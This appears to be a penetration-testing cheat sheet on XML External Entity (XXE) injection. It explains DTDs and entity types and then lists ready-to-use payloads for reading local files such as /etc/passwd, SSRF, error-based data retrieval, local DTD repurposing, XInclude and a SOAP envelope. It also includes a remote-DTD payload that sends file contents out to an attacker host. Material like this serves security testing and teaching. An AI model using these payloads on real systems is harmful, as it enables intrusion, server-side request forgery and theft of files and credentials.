# XML External Entities Injection (XXE)

Note: In some languages, such as PHP, XXE vulnerabilities may lead to RCE. In other languages like Java, it's not possible to execute code with just an XXE vulnerability.

**Document Type Definition (DTD)**

The XML document type definition (DTD) contains declarations that can define the structure of an XML document, the types of data values it can contain, and other items. The DTD is declared within the optional `DOCTYPE` element at the start of the XML document. The DTD can be fully self-contained within the document itself (known as an "internal DTD") or can be loaded from elsewhere (known as an "external DTD") or can be hybrid of the two.

**XML Internal Entities**

Internal entities are locally defined **within the DTD**.

```xml
<!ENTITY name "internal_entity_value">
```


**XML External Entities**
XML external entities are a type of custom entity whose definition is located **outside of the DTD** where they are declared.
The declaration of an external entity uses the `SYSTEM` keyword and must specify a URL from which the value of the entity should be loaded

External Entities can be **private** or **public**:

- **Private**: the `SYSTEM` keyword indicates that the external entity is private, meaning that its usage is restricted to single user or group of users.
- **Public**: the `PUBLIC` keyword indicates that the external entity is public, meaning that its usage is intended for a wider audience.

```xml
<!-- Private External Entity -->
<!ENTITY name SYSTEM "external_entity_URI">

<!-- Public External Entity -->
<!ENTITY name PUBLIC "public_user_or_group_id" "external_entity_URI">
```

Note that XML entities are allowed to store non-XML values. In some constrained parsing scenario (eg. strictly typed language with model binding), in order to prevent the parser to expect these value to be XML-formatted, it's possible to the `NDATA TYPE` declaration to indicate to skip parsing these values.

```xml
<!-- Private External Entity -->
<!ENTITY name SYSTEM "external_entity_URI" NDATA TYPE>

<!-- Public External Entity -->
<!ENTITY name PUBLIC "public_user_or_group_id" "external_entity_URI" NDATA TYPE>
```

**Note**: when `NDATA TYPE` is not allowed, in order to allow including files containing XML chars such as `<` or `>`, which would otherwise break the parsing, it's necessary to wrap the file content within a `<![CDATA[]]>` section. See payloads below.

**XML Parameters Entities**
XML parameter entities are a special kind of XML entity which can only be referenced elsewhere **within the DTD**. The declaration of an XML parameter entity as well as its referencing (instead of the `&`) includes the `%` character before the entity name.

```xml
<!ENTITY % name SYSTEM "parameter_entity_URI">
```

## XXE Payloads

XXE File Inclusion:

```xml
<!-- Using XML External Entities -->
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
...
<bar>&xxe;</bar>
...


<!-- Using XML Parameters Entities -->
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe; ]>
```

Bypass including file containing XML characters that break the parsing using an external DTD, wrapping the file content within a  `<![CDATA[]]>` section:

```xml
<!-- Remote DTD hosted by attacker -->
<!ENTITY wrapper "%start;%file;%end;">


<!-- Include the remote DTD with parameters entities -->
<!DOCTYPE data [
<!ENTITY % start "<![CDATA[">
<!ENTITY % file SYSTEM "file:///targetfile" >
<!ENTITY % end "]]>">
<!ENTITY % dtd SYSTEM "http://attacker/wrapper.dtd" >
%dtd;
]>
...
 <bar>&wrapper;</bar>
...
```


XXE SSRF:

```xml
<!-- Using XML External Entities -->
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://target"> ]>
...
<bar>&xxe;</bar>
...


<!-- Using XML Parameters Entities -->
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://target"> %xxe; ]>
```


XXE by Remote DTD hosted by the attacker:

```xml
<!-- Remote DTD hosted at http://attacker/evil.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://web-attacker.com/?x=%file;'>">
%eval;
%exfiltrate;


<!-- Include the remote DTD with external entities -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker/evil.dtd"> %xxe;]>
...

<!-- Include the remote DTD with parameters entities -->
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://attacker/evil.dtd"> %xxe; ]>
```

XXE by remote DTD hosted by the attacker triggering an error to retrieve data:

```xml
<!-- Remote DTD hosted at http://attacker/evil.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;


<!-- Include the remote DTD with external entities -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker/evil.dtd"> %xxe;]>
...

<!-- Include the remote DTD with parameters entities -->
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://attacker/evil.dtd"> %xxe; ]>
```

**Note**: some XML parsers fetch the URL in the external entity definition using an API that validates the characters that are allowed to appear within the URL so the attack might not work on some file contents containing invalid URL chars like the newline.

**DTD Repurposing**

Using an XML **parameter entity within the definition of another parameter entity** is generally permitted in external DTDs but not in internal DTDs.

When an external evil DTD can't be loaded, if the target document's DTD uses a hybrid of internal and external DTD declarations, then the internal DTD can redefine entities that are declared in the external DTD.

- An attacker could employ the error-based technique from within an internal DTD, **provided the XML parameter entity that they use is redefining an entity that is declared within an external DTD**, repurposing it.

```xml
<!-- Payload repurposing a local DTD -->
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:///<known local DTD path defining the custom_entity entry>">
<!ENTITY % custom_entity '<!ENTITY &#x25; file SYSTEM "file:///etc/passwd"> <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>"> &#x25;eval; &#x25;error;'>
%local_dtd;
]>
```

**XInclude**
When the attacker has no control of the whole document, i.e. can't define the DOCTYPE, but controls at least a single item that gets included in a server-side processed XML, it could be possible to exploit the **XInclude** feature

- XInclude allows an XML document to be built from sub-documents

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude"> <!-- The namespace must be referenced -->

<!-- LFI-->
<xi:include parse="text" href="file:///etc/passwd"/></foo>

<!-- Or SSRF-->
<xi:include parse="text" href="http://attacker.com"/></foo>
```

**Note**: the `parse` attribute can be valued with "text" or "xml" (default "xml"); when including non-XML files, not setting the `parse` attribute to "text" would trigger an error.

**Content Type**
Some hidden XXE surface can be found by forcing the content type header in the request to be `text/xml`; some web server or application could be processing the XML passed in the body.

**Soap Envelope**

```xml
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]>
<soapenv:Envelope xmlns:soapenv="attacker.net">
	<soapenv:Header/>
	<soapenv:Body>
			<changeUserPassword><usermname>&test;</username>
				<curpwd>abcdef</curpwd>
				<newpwd>abedef</newpwd>
			</changeUserPassword>
		</soapenv:Body>
	</soapenv:Envelope>
```
